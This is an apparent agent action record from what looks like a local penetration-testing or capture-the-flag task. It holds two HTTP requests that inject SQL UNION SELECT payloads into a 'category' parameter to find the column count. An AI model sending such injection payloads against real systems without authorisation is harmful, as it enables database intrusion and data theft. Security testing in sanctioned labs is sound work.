# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"sqli_union4","params":{"query":{"category":"Tech' UNION SELECT 1,2,3,4-- -"},"timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"测试 4 列 UNION","tool_name":"do_http_request"},{"identifier":"sqli_union5","params":{"query":{"category":"Tech' UNION SELECT 1,2,3,4,5-- -"},"timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"测试 5 列 UNION","tool_name":"do_http_request"}],"identifier":"sqli_colcount"}
```

